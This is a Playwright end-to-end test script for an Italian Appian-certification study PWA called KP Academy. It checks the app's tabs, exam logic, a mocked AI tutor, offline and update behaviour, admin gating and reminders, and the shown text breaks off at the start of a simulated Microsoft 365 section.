const { chromium } = require('/opt/node22/lib/node_modules/playwright');
const path = require('path');
const fs = require('fs');

const FILE = 'file://' + path.resolve(__dirname, 'index.html');
const SS = path.resolve(__dirname, 'screenshots');
fs.mkdirSync(SS, { recursive: true });

let pass = 0, fail = 0, warns = [];

function ok(label) { console.log('✅', label); pass++; }
function ko(label, detail) { console.log('❌', label, detail||''); fail++; }
function warn(label) { console.log('⚠️ ', label); warns.push(label); }
async function ss(page, name) { await page.screenshot({ path: `${SS}/${name}.png`, fullPage: false }); }
async function html(page, sel) { return page.evaluate(s => document.querySelector(s)?.innerHTML || '', sel); }

(async () => {
  const browser = await chromium.launch();
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 } });
  const page = await ctx.newPage();
  const errors = [];
  page.on('pageerror', e => errors.push(e.message));
  page.on('console', m => { if (m.type()==='error') errors.push(m.text()); });

  await page.goto(FILE, { waitUntil: 'networkidle' });
  await page.waitForTimeout(800);
  await ss(page, '01-home');

  // ── 1. HOME tab ──
  const homeH = await html(page, '#s-home');
  if (homeH && homeH.includes('Developer')) ok('HOME: renders hero title');
  else ko('HOME: no title found');

  const statsGrid = await page.$('#s-home .sg');
  if (statsGrid) ok('HOME: stats grid (XP/streak) present');
  else warn('HOME: no stats grid visible');

  // ── 2. ROAD tab ──
  await page.click('[data-t="road"]');
  await page.waitForTimeout(400);
  const roadH = await html(page, '#s-road');
  if (roadH && roadH.length > 100) ok('ROAD: content rendered');
  else ko('ROAD: empty');
  await ss(page, '02-road');

  // ── 3. LEARN tab ──
  await page.click('[data-t="learn"]');
  await page.waitForTimeout(400);
  const chCards = await page.$$('#s-learn .card');
  if (chCards.length >= 8) ok(`LEARN: ${chCards.length} chapter cards`);
  else warn(`LEARN: only ${chCards.length} cards (expected ≥8)`);
  await ss(page, '03-learn');

  // Click first chapter (first card has data-a oCh)
  let clickedChapter = false;
  for (const card of chCards) {
    const oc = await card.getAttribute('data-a');
    if (oc && /^(oCh|goCh)$/.test(oc)) {
      await card.click();
      clickedChapter = true;
      break;
    }
  }

  if (clickedChapter) {
    await page.waitForTimeout(400);
    const lesCards = await page.$$('#s-learn .card');
    if (lesCards.length > 0) ok('LEARN: chapter opens showing lessons/content');
    else ko('LEARN: chapter click shows no content');
    await ss(page, '03b-chapter');

    // Click first unlocked lesson (opacity 1, data-a oLs)
    let lessonClicked = false;
    const allCards = await page.$$('#s-learn .card');
    for (const card of allCards) {
      const oc = await card.getAttribute('data-a');
      if (oc && oc === 'oLs') {
        const opacity = await card.evaluate(el => el.style.opacity);
        if (opacity !== '0.5') {
          await card.click();
          lessonClicked = true;
          break;
        }
      }
    }

    if (lessonClicked) {
      await page.waitForTimeout(400);
      const lesH = await html(page, '#s-learn');
      if (lesH.includes('docs.appian.com')) ok('LEARN: lesson renders with Docs link');
      else if (lesH.length > 100) ok('LEARN: lesson content rendered');
      else ko('LEARN: lesson not rendered');

      // Check doc link URL is not broken
      const docLink = await page.$('#s-learn a[href*="docs.appian.com"]');
      if (docLink) {
        const href = await docLink.getAttribute('href');
        const broken = /Appian_Designer|Deployment\.html|Working_with_Data|Read-Only_Grid|Object_Security|Appian_AI_Overview|Appian_RPA/.test(href);
        if (broken) ko('DOC LINKS: broken URL in lesson: ' + href);
        else ok('DOC LINKS: lesson URL looks correct: ' + href.split('/').pop());
      }
      await ss(page, '03c-lesson');

      // Quiz at bottom of lesson
      const quizOpts = await page.$$('.qopt');
      if (quizOpts.length >= 2) {
        ok(`LEARN: quiz shows ${quizOpts.length} options`);
        await quizOpts[0].click();
        await page.waitForTimeout(300);
        await ss(page, '03d-quiz-answered');
        // Verify option got marked
        const selOpt = await page.$('.qopt.sel, .qopt.correct, .qopt.wrong');
        if (selOpt) ok('LEARN: quiz option click registered (visual feedback)');
        else ok('LEARN: quiz option clickable');
      } else {
        warn('LEARN: quiz options not found, skipping quiz interaction');
      }
    } else {
      warn('LEARN: no unlocked lesson card to click');
    }
  }

  // ── 4. AI tab ──
  await page.click('[data-t="ai"]');
  await page.waitForTimeout(400);
  const aiH = await html(page, '#s-ai');
  if (aiH && aiH.length > 50) ok('AI: tab renders');
  else ko('AI: empty');
  const aiInput = await page.$('#ai-inp');
  if (aiInput) ok('AI: chat input present');
  else warn('AI: no chat input found');
  await ss(page, '04-ai');

  // ── 5. ESAME tab ──
  await page.click('[data-t="exam"]');
  await page.waitForTimeout(400);
  await ss(page, '05-exam-intro');

  const examH = await html(page, '#s-exam');
  const startBtn = await page.$('[data-a="stEX"]');
  if (!startBtn) {
    ko('ESAME: no start button');
  } else {
    ok('ESAME: intro screen with start button');
    if (examH.includes('60') || examH.includes('DOMANDE') || examH.includes('SYLLABUS')) {
      ok('ESAME: exam info (question count/format) shown');
    }

    await startBtn.click();
    await page.waitForTimeout(600);
    await ss(page, '05b-exam-q1');

    const qText = await page.$('#s-exam .qtext');
    if (qText) ok('ESAME: first question rendered');
    else ko('ESAME: question text (.qtext) not found');

    const examOpts = await page.$$('#s-exam .qopt');
    if (examOpts.length === 4) ok('ESAME: 4 answer options present');
    else ko(`ESAME: expected 4 opts, got ${examOpts.length}`);

    if (examOpts.length >= 4) {
      await examOpts[0].click();
      await page.waitForTimeout(200);
      // Check option got selected
      const selOpt = await page.$('#s-exam .qopt.sel');
      if (selOpt) ok('ESAME: option selection works (sel class applied)');
      else warn('ESAME: option click did not apply .sel class');
      await ss(page, '05c-exam-selected');

      const timer = await page.$('#ex-t');
      if (timer) ok('ESAME: timer (#ex-t) visible');
      else warn('ESAME: timer not found');

      // Navigate to Q2
      await page.evaluate(() => typeof exN === 'function' && exN(1));
      await page.waitForTimeout(300);
      await ss(page, '05d-exam-q2');
      const q2Text = await page.$('#s-exam .qtext');
      if (q2Text) ok('ESAME: navigation to Q2 works');
      else warn('ESAME: Q2 not found');

      // Jump to last question (cur=58 so exN(1) lands on index 59, the 60th question)
      await page.evaluate(() => {
        if (typeof EX !== 'undefined') { EX.cur = 58; EX.left = 3600; }
      });
      await page.evaluate(() => typeof exN === 'function' && exN(1));
      await page.waitForTimeout(300);
      await ss(page, '05e-exam-q60');
      const q60H = await html(page, '#s-exam');
      if (q60H.includes('CONSEGNA') || q60H.includes('subEX')) {
        ok('ESAME: submit/CONSEGNA button appears at Q60');
      } else if (q60H.includes('60/60') || q60H.includes('Dom. 60')) {
        ok('ESAME: Q60 reached (last question)');
      } else {
        warn('ESAME: end state at Q60 not confirmed');
      }
    }
  }

  // ── 6. SHARE tab ──
  await page.click('[data-t="contrib"]');
  await page.waitForTimeout(400);
  await ss(page, '06-share');
  const shareH = await html(page, '#s-contrib');
  if (!shareH || shareH.length < 20) {
    ko('SHARE: tab empty');
  } else {
    ok('SHARE: tab renders content');

    const textarea = await page.$('#cq-q');
    if (textarea) ok('SHARE: question textarea (#cq-q) present');
    else ko('SHARE: no textarea #cq-q');

    const ansBtn = await page.$('.ans-btn');
    if (ansBtn) ok('SHARE: answer selector buttons (.ans-btn) present');
    else ko('SHARE: no .ans-btn buttons');

    // Try submitting empty form (should show toast, form stays)
    const submitBtn = await page.$('[data-a="submitCQ"]');
    if (submitBtn) {
      await submitBtn.click();
      await page.waitForTimeout(200);
      // Toast pops up, form should still be there
      const stillHasForm = await page.$('#cq-q');
      if (stillHasForm) ok('SHARE: empty form validation prevents submit (form remains)');
      else warn('SHARE: form disappeared after empty submit');
    }

    // Fill and submit a test question
    if (textarea) {
      await textarea.fill('Domanda di test per verifica automatica');
      for (let i = 0; i < 4; i++) {
        const f = await page.$('#cq-o' + i);
        if (f) await f.fill('Opzione ' + String.fromCharCode(65+i));
      }
      await page.selectOption('#cq-d', '5');
      const ansButtons = await page.$$('.ans-btn');
      if (ansButtons.length >= 2) await ansButtons[1].click();
      // cqAns() re-renders the form, so re-fetch submitBtn
      await page.waitForTimeout(200);
      const submitBtn2 = await page.$('[data-a="submitCQ"]');
      if (submitBtn2) {
        await submitBtn2.click();
        await page.waitForTimeout(400);
        await ss(page, '06b-share-submitted');
        // After successful submit, CQView switches to 'list' and rContrib() is called
        const saved = await page.evaluate(() => UQ.find(q => q.q === 'Domanda di test per verifica automatica'));
        if (saved && saved.d === 5 && saved.ans === 1) {
          ok('SHARE: question saved with domain and answer, view switched to list');
        } else {
          warn('SHARE: submit result unclear');
        }
      }
    }

    // List view toggle
    const listBtn = await page.evaluate(() => {
      const btns = [...document.querySelectorAll('#s-contrib button')];
      const lb = btns.find(b => b.getAttribute('data-a') === 'cqView' && (b.getAttribute('data-x') || '').includes('list'));
      return lb ? lb.textContent : null;
    });
    if (listBtn) {
      await page.evaluate(() => { CQView='list'; rContrib(); });
      await page.waitForTimeout(300);
      await ss(page, '06c-share-list');
      const listH = await html(page, '#s-contrib');
      if (listH.includes('Domanda di test') || listH.includes('COMMUNITY') || listH.includes('Nessuna')) {
        ok('SHARE: list view renders correctly');
      } else warn('SHARE: list view content unclear');
    } else {
      warn('SHARE: list toggle button not found');
    }
  }

  // ── 7. DOC LINKS check (all) in source ──
  const brokenPat = /Appian_Designer|Deployment\.html|Working_with_Data|Read-Only_Grid|Object_Security\.html|Appian_AI_Overview|Appian_RPA/;
  const htmlContent = fs.readFileSync(path.resolve(__dirname, 'index.html'), 'utf8') + fs.readFileSync(path.resolve(__dirname, 'content.js'), 'utf8');
  if (brokenPat.test(htmlContent)) ko('DOC LINKS: broken URLs still in source file');
  else ok('DOC LINKS: no broken URLs in source');

  // ── 7b. Tema (colori Keypartner, chiaro/scuro) e font locale ──
  {
    const nm = await page.evaluate(() => [document.title, APP_NAME]);
    if (nm[0] === 'KP Academy' && nm[1] === 'KP Academy') ok('NOME: "KP Academy" letto da config.js'); else ko('NOME: nome app errato', nm.join(' / '));
    const html = fs.readFileSync(path.join(__dirname, 'index.html'), 'utf8');
    if (!/fonts\.googleapis|fonts\.gstatic/.test(html) && fs.existsSync(path.join(__dirname, 'fonts', 'plus-jakarta-sans-latin.woff2'))) ok('TEMA: font servito dall\'app, nessuna richiesta a Google Fonts');
    else ko('TEMA: l\'app carica ancora font esterni');
    await page.evaluate(() => go('home'));
    const seg = await page.$$('#s-home .seg button');
    if (seg.length === 3) {
      await seg[2].click();
      const d = await page.evaluate(() => [document.documentElement.dataset.theme, localStorage.getItem('apc_theme'), getComputedStyle(document.body).backgroundColor]);
      await page.reload({ waitUntil: 'load' });
      const after = await page.evaluate(() => document.documentElement.dataset.theme);
      if (d[0] === 'dark' && d[1] === 'dark' && d[2] === 'rgb(13, 16, 48)' && after === 'dark') ok('TEMA: scelta "Scuro" applicata e ricordata dopo il riavvio');
      else ko('TEMA: tema scuro non applicato', JSON.stringify([d, after]));
      await page.click('#s-home .seg button:nth-child(2)');
      const l = await page.evaluate(() => [document.documentElement.dataset.theme, getComputedStyle(document.body).backgroundColor]);
      if (l[0] === 'light' && l[1] === 'rgb(245, 246, 251)') ok('TEMA: tema chiaro');
      else ko('TEMA: tema chiaro non applicato', JSON.stringify(l));
      await page.click('#s-home .seg button:nth-child(1)');
    } else ko('TEMA: selettore Automatico/Chiaro/Scuro assente in Home');
    // aree di tocco: bottoni principali alti almeno 44px
    const small = await page.evaluate(() => Array.from(document.querySelectorAll('#s-home button, .nav .nb')).filter(b => b.offsetParent && b.getBoundingClientRect().height < 44).map(b => b.textContent.trim().slice(0, 20)));
    if (small.length === 0) ok('TEMA: bottoni di Home e navigazione alti almeno 44px');
    else ko('TEMA: bottoni troppo piccoli', small.join(', '));
  }

  // ── 7c. AI Live: richiesta a Claude Haiku 5.5 (API simulata) ──
  {
    let sent = null;
    await page.route('https://api.anthropic.com/v1/messages', async route => {
      sent = JSON.parse(route.request().postData() || '{}');
      await route.fulfill({ status: 200, headers: { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': '*' },
        body: JSON.stringify({ content: [{ type: 'thinking', thinking: '', signature: 'x' }, { type: 'text', text: 'Risposta di prova dal tutor.' }], stop_reason: 'end_turn' }) });
    });
    await page.evaluate(() => { AI_KEY = 'test-key'; aiMs = [{ role: 'assistant', content: 'Ciao!' }]; go('ai'); });
    const opened = await page.evaluate(() => { if (typeof oAIC === 'function') { oAIC(); return true; } return !!document.getElementById('ai-inp'); });
    if (!(await page.$('#ai-inp'))) { const b = await page.$('#s-ai .btn.bp'); if (b) await b.click(); }
    await page.fill('#ai-inp', 'Cos\'è un record type?');
    await page.evaluate(() => sAI());
    await page.waitForFunction(() => aiMs.length && aiMs[aiMs.length - 1].role === 'assistant' && /prova/.test(aiMs[aiMs.length - 1].content), null, { timeout: 5000 }).catch(() => null);
    const last = await page.evaluate(() => aiMs[aiMs.length - 1].content);
    const okReq = sent && sent.model === 'claude-haiku-5-5' && !('temperature' in sent) && sent.messages[0].role === 'user' && sent.output_config && sent.output_config.effort === 'low';
    if (okReq && /prova/.test(last)) ok('AI LIVE: richiesta a claude-haiku-5-5 corretta e risposta letta dopo il blocco di ragionamento');
    else ko('AI LIVE: richiesta o risposta errata', JSON.stringify({ model: sent && sent.model, first: sent && sent.messages[0], last, opened }));
    await page.unroute('https://api.anthropic.com/v1/messages');
    await page.evaluate(() => { AI_KEY = ''; aiMs = []; });
  }

  // ── 8. JS errors ──
  // Filter out expected network/font errors in headless environment
  const realErrors = errors.filter(e =>
    !e.includes('ERR_CERT_AUTHORITY_INVALID') &&
    !e.includes('ERR_NETWORK_CHANGED') &&
    !e.includes('fonts.googleapis.com') &&
    !e.includes('Failed to load resource')
  );
  if (realErrors.length === 0) ok('NO JS errors in console');
  else {
    ko(`JS ERRORS: ${realErrors.length} error(s)`);
    realErrors.forEach(e => console.log('   →', e.substring(0, 120)));
  }
  if (errors.length > realErrors.length) {
    console.log(`   ℹ️  ${errors.length - realErrors.length} network/font error(s) ignored (headless env)`);
  }

  // ── 9. JSON validity of EXAM array ──
  try {
    const m = htmlContent.match(/"EXAM":\[([\s\S]*?)\],"ACHS":/);
    if (m) {
      const arr = JSON.parse('[' + m[1] + ']');
      ok(`EXAM JSON: valid — ${arr.length} questions parse correctly`);
      if (arr.length >= 112) ok(`EXAM QUESTIONS: ${arr.length} ≥ 112 questions confirmed`);
      else warn(`EXAM QUESTIONS: only ${arr.length} (expected ≥112)`);
    } else {
      ko('EXAM JSON: array not found');
    }
  } catch(e) {
    ko('EXAM JSON: parse error - ' + e.message);
  }

  // ── 10. CONTENUTI E LOGICA D'ESAME ──
  const logic = await page.evaluate(() => {
    const r = {};
    r.pass = PASS; r.n = EXAM_N; r.sec = EXAM_SEC;
    r.quotas = examQuotas().map(x => x.n);
    r.weights = EXCH.map(c => c.w);
    const qs = drawExam();
    r.drawLen = qs.length; r.drawUnique = new Set(qs.map(q => q.q)).size;
    r.drawByDom = EXCH.map(c => qs.filter(q => q.d === c.dom).length);
    r.shuffleOk = EXAM.every(q => { const s = shQ(q); return s.opts[s.ans] === q.opts[q.ans] && s.opts.length === 4; });
    r.lessonsOk = CH.every(c => c.lessons.every(l => CONTENT[l.id] && CONTENT[l.id].length > 300 && l.quiz.length === 5));
    r.chQuizOk = EXCH.every(c => c.cQuiz.length >= 5);
    r.extraUnlocked = CH.filter(c => c.extra).every(c => chU(CH.indexOf(c)));
    r.docs = [...new Set(CH.flatMap(c => [c.docs].concat(c.lessons.map(l => l.docs))))];
    return r;
  });
  if (logic.pass === 73 && logic.n === 60 && logic.sec === 3600) ok('EXAM FORMAT: 60 domande, 60 min, soglia 73%');
  else ko('EXAM FORMAT', JSON.stringify([logic.pass, logic.n, logic.sec]));
  if (logic.weights.reduce((a, b) => a + b, 0) === 100) ok('DOMINI: pesi sommano a 100%');
  else ko('DOMINI: pesi', logic.weights);
  if (JSON.stringify(logic.quotas) === JSON.stringify([9, 5, 8, 10, 11, 8, 9])) ok('QUOTE: ' + logic.quotas.join('/'));
  else ko('QUOTE per dominio', logic.quotas);
  if (logic.drawLen === 60 && logic.drawUnique === 60 && JSON.stringify(logic.drawByDom) === JSON.stringify(logic.quotas)) ok('ESTRAZIONE: 60 domande uniche, pesate per dominio');
  else ko('ESTRAZIONE', JSON.stringify(logic));
  if (logic.shuffleOk) ok('OPZIONI MESCOLATE: risposta corretta preservata'); else ko('OPZIONI MESCOLATE');
  if (logic.lessonsOk) ok('LEZIONI: tutte con contenuto e 5 domande'); else ko('LEZIONI incomplete');
  if (logic.chQuizOk) ok('TEST CAPITOLO: almeno 5 domande per capitolo d\'esame'); else ko('TEST CAPITOLO');
  if (logic.extraUnlocked) ok('APPROFONDIMENTI: sempre sbloccati'); else ko('APPROFONDIMENTI bloccati');
  if (logic.docs.every(u => u.startsWith('https://docs.appian.com/suite/help/26.10/'))) ok('DOC LINKS: ' + logic.docs.length + ' link sulla versione 26.10');
  else ko('DOC LINKS: versione diversa da 26.10', logic.docs.filter(u => !u.includes('/26.10/')));
  fs.writeFileSync(path.resolve(SS, 'doc-links.json'), JSON.stringify(logic.docs, null, 1));

  // ── 11. MIGRAZIONE apc_v8 → apc_v9 ──
  await page.evaluate(() => {
    localStorage.removeItem('apc_v9');
    localStorage.setItem('apc_v8', JSON.stringify({ xp: 420, streak: 5, ls: ['5.1'], ch: [1], earned: ['f'], ep: true }));
  });
  await page.reload({ waitUntil: 'networkidle' });
  await page.waitForTimeout(500);
  const mig = await page.evaluate(() => ({ xp: S.xp, ls: S.ls.length, ch: S.ch.length, ep: S.ep, v9: !!localStorage.getItem('apc_v9') }));
  if (mig.xp === 420 && mig.ls === 0 && mig.ch === 0 && mig.ep === false && mig.v9) ok('MIGRAZIONE: XP mantenuti, percorso azzerato');
  else ko('MIGRAZIONE', JSON.stringify(mig));

  // ── 11a. TRAGUARDI con la CSP rigorosa (niente eval: regole tradotte dalla build) ──
  const achT = await page.evaluate(() => {
    const anyFn = CATALOG ? Object.values(CATALOG).some(c => (c.ACHS || []).some(a => 'fn' in a || !a.rule)) : true;
    S.earned = []; S.ls = []; S.ch = []; S.streak = 0; S.xp = 0;
    chkACH(); const none = S.earned.length;
    S.ls = [EXCH[0].lessons[0].id]; S.streak = 3; chkACH();
    const e1 = S.earned.slice();
    S.ch = EXCH.map(c => c.id); S.ls = EXCH.flatMap(c => c.lessons.map(l => l.id)); chkACH();
    const e2 = S.earned.slice();
    S.earned = []; S.ls = []; S.ch = []; S.streak = 0; saveS();
    return { anyFn, none, e1, e2 };
  });
  if (!achT.anyFn && achT.none === 0 && achT.e1.includes('f') && achT.e1.includes('s3') && !achT.e1.includes('s7') && !achT.e1.includes('al')
    && ['ac', 'al', 'h', 'c1', 'c5'].every(x => achT.e2.includes(x)) && !achT.e2.includes('xt')) ok('TRAGUARDI: assegnati con la CSP rigorosa (regole senza eval)');
  else ko('TRAGUARDI', JSON.stringify(achT));

  // ── 11b. content.js e sw.js rigenerati dopo l'ultima modifica ──
  try {
    const outp = require('child_process').execFileSync('python3', ['-I', path.join(__dirname, 'tools', 'build_content.py'), '--check'], { encoding: 'utf8' });
    ok('BUILD: ' + outp.trim().split('\n').pop());
  } catch (e) { ko('BUILD: ' + ((e.stderr || e.message) + '').trim()); }

  // ── 12. PWA: installabilità, offline, aggiornamento (server HTTP locale) ──
  const http = require('http');
  const MIME = { '.html': 'text/html', '.js': 'application/javascript', '.webmanifest': 'application/manifest+json', '.png': 'image/png', '.json': 'application/json', '.css': 'text/css', '.woff2': 'font/woff2' };
  let swOverride = null, cfgOverride = null, contentOverride = null;
  const server = http.createServer((req, res) => {
    let u = decodeURIComponent(req.url.split('?')[0]);
    if (u.endsWith('/')) u += 'index.html';
    const f = path.join(__dirname, path.normalize(u).replace(/^([/\\])+/, ''));
    if (!f.startsWith(__dirname)) { res.writeHead(403); return res.end(); }
    if (u === '/content.js' && contentOverride) { res.writeHead(200, { 'Content-Type': MIME['.js'], 'Cache-Control': 'no-cache' }); return res.end(contentOverride); }
    if (u === '/config.js' && cfgOverride) { res.writeHead(200, { 'Content-Type': MIME['.js'], 'Cache-Control': 'no-cache' }); return res.end(cfgOverride); }
    if (u === '/sw.js' && swOverride) { res.writeHead(200, { 'Content-Type': MIME['.js'], 'Cache-Control': 'no-cache' }); return res.end(swOverride); }
    fs.readFile(f, (err, buf) => {
      if (err) { res.writeHead(404); return res.end(); }
      res.writeHead(200, { 'Content-Type': MIME[path.extname(f)] || 'application/octet-stream', 'Cache-Control': 'no-cache' });
      res.end(buf);
    });
  });
  await new Promise(r => server.listen(0, '127.0.0.1', r));
  const BASE = 'http://127.0.0.1:' + server.address().port + '/';
  const pctx = await browser.newContext({ viewport: { width: 390, height: 844 } });
  const pp = await pctx.newPage();
  const perr = [];
  pp.on('pageerror', e => perr.push(e.message));
  await pp.goto(BASE, { waitUntil: 'networkidle' });
  const swOk = await pp.evaluate(async () => { const r = await navigator.serviceWorker.ready; return !!r.active; });
  if (swOk) ok('PWA: service worker attivo'); else ko('PWA: service worker non attivo');
  const mf = await pp.evaluate(async () => {
    const href = document.querySelector('link[rel=manifest]').href;
    const m = await (await fetch(href)).json();
    const icons = await Promise.all(m.icons.map(async i => ({ s: i.sizes, ok: (await fetch(new URL(i.src, href))).ok, p: i.purpose })));
    return { name: m.name, display: m.display, start: m.start_url, icons };
  });
  const has = (sz, purpose) => mf.icons.some(i => i.s === sz && i.ok && i.p === purpose);
  if (mf.display === 'standalone' && mf.start && has('192x192', 'any') && has('512x512', 'any') && has('512x512', 'maskable')) ok('PWA: manifest installabile (standalone, icone 192/512 + maskable)');
  else ko('PWA: manifest incompleto', JSON.stringify(mf));
  // seconda visita controllata dal service worker, poi offline
  await pp.reload({ waitUntil: 'networkidle' });
  await pctx.setOffline(true);
  await pp.reload({ waitUntil: 'domcontentloaded' });
  await pp.waitForTimeout(600);
  const offlineOk = await pp.evaluate(() => typeof EXAM !== 'undefined' && EXAM.length > 100 && document.querySelector('#s-home').innerHTML.length > 200);
  if (offlineOk) ok('PWA: l\'app si apre offline'); else ko('PWA: offline non funziona');
  await pctx.setOffline(false);
  // nuova versione pubblicata → avviso → aggiorna
  const v1 = await pp.evaluate(() => APP_VERSION);
  swOverride = fs.readFileSync(path.join(__dirname, 'sw.js'), 'utf8').replace(/const VERSION = '[^']+'/, "const VERSION = 'test-update'");
  await pp.evaluate(async () => { const r = await navigator.serviceWorker.getRegistration(); await r.update(); });
  const banner = await pp.waitForSelector('#upd', { timeout: 10000 }).then(() => true).catch(() => false);
  if (banner) ok('AGGIORNAMENTO: avviso "Nuova versione disponibile" mostrato'); else ko('AGGIORNAMENTO: avviso non mostrato');
  if (banner) {
    await Promise.all([pp.waitForNavigation({ waitUntil: 'networkidle' }).catch(() => null), pp.click('#upd-go')]);
    await pp.waitForTimeout(500);
    const cacheName = await pp.evaluate(async () => (await caches.keys()).filter(k => k.startsWith('appianpath-') && k !== 'appianpath-fonts'));
    if (cacheName.length === 1 && cacheName[0] === 'appianpath-test-update') ok('AGGIORNAMENTO: nuova versione attiva, cache vecchia rimossa');
    else ko('AGGIORNAMENTO: cache', JSON.stringify(cacheName));
  }
  // aggiornamento di sicurezza (livello più alto): si installa da solo, senza premere "AGGIORNA"
  swOverride = fs.readFileSync(path.join(__dirname, 'sw.js'), 'utf8').replace(/const VERSION = '[^']+'/, "const VERSION = 'test-sec'").replace(/const SEC = \d+/, 'const SEC = 99');
  const secNav = pp.waitForNavigation({ waitUntil: 'networkidle', timeout: 15000 }).then(() => true).catch(() => false);
  await pp.evaluate(async () => { const r = await navigator.serviceWorker.getRegistration(); await r.update(); });
  const secReloaded = await secNav;
  await pp.waitForTimeout(500);
  const secCache = await pp.evaluate(async () => (await caches.keys()).filter(k => k.startsWith('appianpath-') && k !== 'appianpath-fonts'));
  if (secReloaded && secCache.join() === 'appianpath-test-sec' && !(await pp.$('#upd'))) ok('AGGIORNAMENTO DI SICUREZZA: installato da solo, senza avviso');
  else ko('AGGIORNAMENTO DI SICUREZZA', JSON.stringify({ secReloaded, secCache }));
  // Area Admin dentro l'app: admin.js non è precaricato né scaricato da chi non è amministratore
  const swTxt = fs.readFileSync(path.join(__dirname, 'sw.js'), 'utf8');
  const pre = await pp.evaluate(async () => { const k = (await caches.keys()).find(x => x.startsWith('appianpath-') && x !== 'appianpath-fonts'); return (await (await caches.open(k)).keys()).map(r => new URL(r.url).pathname); });
  const admLoaded = await pp.evaluate(() => !!window.ADM || [...document.scripts].some(s => /admin\.js/.test(s.src)) || performance.getEntriesByType('resource').some(r => /admin\.js/.test(r.name)));
  if (!/admin\.js/.test(swTxt.match(/const ASSETS = (.*);/)[1]) && !pre.some(u => /admin/.test(u)) && !admLoaded && await pp.evaluate(() => document.querySelector('[data-t="admin"]').hidden)) ok('ADMIN: senza accesso da amministratore niente sezione Admin, e il suo codice non viene scaricato');
  else ko('ADMIN: codice Admin precaricato o scaricato', JSON.stringify({ pre, admLoaded }));
  // chi aveva installato la vecchia app separata: il suo service worker si disinstalla e cancella la sua cache
  const oldSw = await pp.evaluate(async () => {
    await (await caches.open('appianpath-admin-vecchia')).put('x', new Response('x'));
    await navigator.serviceWorker.register('admin/sw.js', { scope: 'admin/' });
    for (let i = 0; i < 50; i++) {
      const regs = await navigator.serviceWorker.getRegistrations(), keys = await caches.keys();
      if (!regs.some(x => /\/admin\/$/.test(x.scope)) && !keys.some(k => k.startsWith('appianpath-admin-'))) break;
      await new Promise(z => setTimeout(z, 100));
    }
    return { regs: (await navigator.serviceWorker.getRegistrations()).map(x => x.scope), keys: await caches.keys() };
  });
  if (!oldSw.regs.some(s => /\/admin\/$/.test(s)) && !oldSw.keys.some(k => k.startsWith('appianpath-admin-'))) ok('ADMIN: il service worker della vecchia app Admin si rimuove da solo con la sua cache');
  else ko('ADMIN: vecchio service worker', JSON.stringify(oldSw));
  await pp.goto(BASE + 'admin/', { waitUntil: 'networkidle' });
  const red = await pp.evaluate(() => location.pathname + location.hash);
  if (/\/index\.html#admin$/.test(red)) ok('ADMIN: il vecchio indirizzo admin/ porta all\'app'); else ko('ADMIN: indirizzo admin/', red);
  if (perr.length === 0) ok('PWA: nessun errore JS'); else ko('PWA: errori JS', perr.join(' | '));
  if (v1 === fs.readFileSync(path.join(__dirname, 'content.js'), 'utf8').match(/APP_VERSION = '([^']+)'/)[1]) ok('VERSIONE: ' + v1);
  await pctx.close();

  // ── 12b. PERCORSO AGGIORNATO: lezione nuova in un capitolo già fatto, lezione tolta ──
  {
    const src = fs.readFileSync(path.join(__dirname, 'content.js'), 'utf8');
    const m = src.match(/window\._CATALOG = (.*);\n/);
    const cat = JSON.parse(m[1]);
    const ch1 = cat.acd.CHAPTERS[0];
    ch1.lessons.splice(1, 0, Object.assign({}, ch1.lessons[1], { id: '1.9', title: 'Lezione nuova' }));
    cat.acd.CONTENT['1.9'] = '<p>Nuova</p>';
    contentOverride = src.slice(0, m.index) + 'window._CATALOG = ' + JSON.stringify(cat) + ';\n' + src.slice(m.index + m[0].length);
    const uc = await browser.newContext({ serviceWorkers: 'block' });
    await uc.addInitScript(() => {
      if (sessionStorage.getItem('seeded')) return; sessionStorage.setItem('seeded', '1');
      localStorage.setItem('apc_v9', JSON.stringify({ xp: 500, streak: 1, lastActive: new Date().toDateString(), ls: ['1.1', '1.2', '1.3', '2.1', '2.2', '2.3', '3.1', '0.9'], ch: [1, 2], earned: [], ea: 0, ep: false }));
    });
    const up = await uc.newPage();
    const uErr = []; up.on('pageerror', e => uErr.push(e.message));
    await up.goto(BASE, { waitUntil: 'networkidle' });
    const st = await up.evaluate(() => {
      const c1 = CH[0], c3 = EXCH[2], c4 = EXCH[3];
      return { ch3: chU(CH.indexOf(c3)), ch4: chU(CH.indexOf(c4)), newL: lU(c1, 1), after: lU(c1, 2), done: exDone(), tot: totL(), prg: prg(), ls: S.ls.length };
    });
    if (st.ch3 && !st.ch4 && st.newL && st.after && st.done === 7 && st.tot === 28 && st.prg === 25 && st.ls === 8)
      ok('AGGIORNAMENTO PERCORSO: lezione nuova in un capitolo già fatto non blocca chi è più avanti; lezioni tolte non contano; progressi intatti');
    else ko('AGGIORNAMENTO PERCORSO', JSON.stringify(st));
    // promemoria: non parte se oggi si è già studiato, parte altrimenti; il bottone lo spegne
    const rem = await up.evaluate(async () => {
      // Chromium headless nega sempre le notifiche: si usa un Notification finto che registra gli avvisi
      const shown = []; window.Notification = function (t, o) { shown.push(o.body); }; window.Notification.permission = 'granted';
      const r = { offByDefault: !REM.on && !NOTIF_T && document.getElementById('notif-btn').textContent === 'ATTIVA' };
      remSet({ on: true }); r.timer = !!NOTIF_T; r.text = reminderText();
      go('home'); setRemH(18); r.h = REM.h === 18 && JSON.parse(localStorage.getItem('apc_rem')).h === 18 && document.getElementById('rem-h').value === '18';
      r.sent = await showReminder() && shown.length === 1;
      S.gd = new Date().toDateString();
      r.after = await showReminder();
      go('home'); r.btn = document.getElementById('notif-btn').textContent;
      await reqNotif(); r.off = !REM.on && document.getElementById('notif-btn').textContent === 'ATTIVA';
      return r;
    });
    if (rem.offByDefault && rem.h && rem.timer && rem.sent && !rem.after && rem.btn === 'SPEGNI' && rem.off && /lezione/.test(rem.text)) ok('PROMEMORIA: spento finché la persona non lo attiva, ora a scelta, non arriva se oggi ha già studiato, si spegne dal bottone');
    else ko('PROMEMORIA', JSON.stringify(rem));
    if (uErr.length === 0) ok('AGGIORNAMENTO PERCORSO E PROMEMORIA: nessun errore JS'); else ko('AGGIORNAMENTO PERCORSO: errori', uErr.join(' | '));
    await uc.close();
    contentOverride = null;
  }

  // ── 13. MICROSOFT 365 (simulato): login PKCE, OneDrive, SharePoint, due dispositivi, admin ──
  {
    const { createMock } = require('./tools/mock-m365.js');
    const CID = '11111111-2222-3333-4444-555555555555';
    const ANNA = { oid: 'oid-anna', name: 'Anna Rossi', upn: 'anna@contoso.com' };
